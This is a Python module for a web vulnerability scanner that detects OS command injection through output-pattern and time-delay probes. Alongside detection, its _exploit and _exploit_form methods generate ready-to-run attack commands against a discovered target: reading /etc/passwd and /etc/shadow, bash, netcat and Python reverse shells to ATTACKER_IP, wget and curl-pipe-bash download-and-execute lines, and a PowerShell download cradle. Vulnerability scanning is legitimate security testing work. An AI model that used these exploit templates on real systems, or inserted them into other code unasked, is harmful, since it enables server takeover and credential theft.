import re
import time
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
from .base import BaseScanner
from ..models import Vulnerability, Severity, VulnType, Form
from ..payloads import CMD_INJECTION

class CMDiScanner(BaseScanner):
    
    CMD_PARAMS = [
        'cmd', 'exec', 'command', 'execute', 'run', 'ping', 'query',
        'jump', 'code', 'reg', 'do', 'func', 'arg', 'option', 'load',
        'process', 'step', 'read', 'function', 'req', 'feature',
        'exe', 'module', 'payload', 'daemon', 'upload', 'dir',
        'download', 'log', 'ip', 'cli', 'host', 'hostname',
    ]
    
    CMD_OUTPUTS = [
        (r'uid=\d+', 'Unix id output'),
        (r'root:.*:0:0', '/etc/passwd content'),
        (r'Linux\s+\S+\s+\d+\.\d+', 'uname output'),
        (r'Directory of', 'Windows dir output'),
        (r'Volume Serial Number', 'Windows dir output'),
        (r'total \d+', 'ls -la output'),
        (r'drwx', 'ls -la output'),
        (r'-rw-', 'ls -la output'),
        (r'PING \S+ \(\d+\.\d+\.\d+\.\d+\)', 'ping output'),
        (r'\d+ bytes from', 'ping output'),
        (r'TTL=\d+', 'ping output'),
        (r'GNU coreutils', 'GNU tool output'),
        (r'BusyBox', 'BusyBox output'),
    ]

    def scan(self, urls: list[str], forms: list[Form]) -> list[Vulnerability]:
        vulns = []
        for url in urls:
            vulns.extend(self._check_url(url))
        for form in forms:
            vulns.extend(self._check_form(form))
        return vulns

    def _check_url(self, url: str) -> list[Vulnerability]:
        vulns = []
        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        
        for param, values in params.items():
            param_lower = param.lower()
            if not any(s in param_lower for s in self.CMD_PARAMS):
                continue
            
            self.log(f"CMDi check: {param}")
            
            v = self._test_output(url, param, values[0] if values else '')
            if v:
                vulns.append(v)
                continue
            
            if self.config.aggressive:
                v = self._test_time(url, param, values[0] if values else '')
                if v:
                    vulns.append(v)
        
        return vulns

    def _check_form(self, form: Form) -> list[Vulnerability]:
        vulns = []
        
        for field in form.fields:
            if not any(s in field.name.lower() for s in self.CMD_PARAMS):
                continue
            
            base = {f.name: f.value or 'test' for f in form.fields if f.name}
            
            for payload in CMD_INJECTION[:10]:
                data = base.copy()
                data[field.name] = (field.value or '') + payload
                
                r = self.post(form.action, data) if form.method == 'POST' else self.get(f"{form.action}?{urlencode(data)}")
                
                if r:
                    evidence = self._detect_output(r.text)
                    if evidence:
                        vulns.append(Vulnerability(
                            vuln_type=VulnType.RCE,
                            severity=Severity.CRITICAL,
                            url=form.action,
                            param=field.name,
                            payload=payload,
                            evidence=evidence,
                            description=f"Command Injection in form field '{field.name}'",
                            impact="Full server compromise. Execute arbitrary commands. Data theft. Lateral movement.",
                            remediation="Never pass user input to shell. Use parameterized commands. Whitelist allowed values.",
                            exploit=self._exploit_form(form, field.name),
                            cvss=9.8,
                            confidence=0.95,
                        ))
                        self.log(f"CMDi Form: {field.name}", "vuln")
                        return vulns
        
        return vulns

    def _test_output(self, url: str, param: str, orig: str) -> Vulnerability | None:
        for payload in CMD_INJECTION[:15]:
            r = self.get(self._inject(url, param, orig + payload))
            if r:
                evidence = self._detect_output(r.text)
                if evidence:
                    self.log(f"CMDi: {param}", "vuln")
                    return Vulnerability(
                        vuln_type=VulnType.RCE,
                        severity=Severity.CRITICAL,
                        url=url,
                        param=param,
                        payload=payload,
                        evidence=evidence,
                        description=f"Command Injection in '{param}'",
                        impact="Full server compromise. RCE.",
                        remediation="Never pass user input to shell commands.",
                        exploit=self._exploit(url, param, orig),
                        cvss=9.8,
                        confidence=0.95,
                    )
        return None

    def _test_time(self, url: str, param: str, orig: str) -> Vulnerability | None:
        baseline = []
        for _ in range(2):
            t = time.time()
            self.get(url)
            baseline.append(time.time() - t)
        avg = sum(baseline) / len(baseline)
        
        time_payloads = [
            '; sleep 5', '| sleep 5', '`sleep 5`', '$(sleep 5)',
            '& timeout /t 5', '| ping -n 5 127.0.0.1',
        ]
        
        for payload in time_payloads:
            t = time.time()
            self.get(self._inject(url, param, orig + payload))
            elapsed = time.time() - t
            
            if elapsed > avg + 4:
                self.log(f"CMDi Time: {param}", "vuln")
                return Vulnerability(
                    vuln_type=VulnType.RCE,
                    severity=Severity.CRITICAL,
                    url=url,
                    param=param,
                    payload=payload,
                    evidence=f"Response delay: {elapsed:.1f}s (baseline: {avg:.1f}s)",
                    description=f"Time-based Command Injection in '{param}'",
                    impact="Blind RCE. Full server compromise.",
                    remediation="Never use shell commands with user input.",
                    exploit=self._exploit(url, param, orig),
                    cvss=9.8,
                    confidence=0.85,
                )
        
        return None

    def _detect_output(self, text: str) -> str | None:
        for pattern, desc in self.CMD_OUTPUTS:
            if re.search(pattern, text):
                match = re.search(pattern, text)
                return f"{desc}: {match.group()}"
        return None

    def _inject(self, url: str, param: str, value: str) -> str:
        p = urlparse(url)
        params = parse_qs(p.query, keep_blank_values=True)
        params[param] = [value]
        return urlunparse((p.scheme, p.netloc, p.path, '', urlencode(params, doseq=True), ''))

    def _exploit(self, url: str, param: str, orig: str) -> str:
        return f"""# COMMAND EXECUTION

# Basic commands
curl "{self._inject(url, param, orig + '; id')}"
curl "{self._inject(url, param, orig + '| whoami')}"
curl "{self._inject(url, param, orig + '`id`')}"

# Read sensitive files
curl "{self._inject(url, param, orig + '; cat /etc/passwd')}"
curl "{self._inject(url, param, orig + '; cat /etc/shadow')}"

# Reverse shell
curl "{self._inject(url, param, orig + '; bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1')}"
curl "{self._inject(url, param, orig + '| nc ATTACKER_IP 4444 -e /bin/bash')}"
curl "{self._inject(url, param, orig + '; python -c \"import socket,subprocess,os;s=socket.socket();s.connect((\\\"ATTACKER_IP\\\",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\\\"sh\\\",\\\"-i\\\"])\"')}"

# Download & execute
curl "{self._inject(url, param, orig + '; wget http://ATTACKER_IP/shell.sh -O /tmp/s && chmod +x /tmp/s && /tmp/s')}"
curl "{self._inject(url, param, orig + '; curl http://ATTACKER_IP/shell.sh | bash')}"

# Windows
curl "{self._inject(url, param, orig + '& whoami')}"
curl "{self._inject(url, param, orig + '| powershell -c IEX(New-Object Net.WebClient).DownloadString(\"http://ATTACKER_IP/shell.ps1\")')}"
"""

    def _exploit_form(self, form: Form, field: str) -> str:
        return f"""# COMMAND INJECTION VIA FORM

curl -X POST "{form.action}" -d "{field}=test;id"
curl -X POST "{form.action}" -d "{field}=test|whoami"
curl -X POST "{form.action}" -d "{field}=test\`cat /etc/passwd\`"

# REVERSE SHELL
curl -X POST "{form.action}" -d "{field}=;bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1"
"""
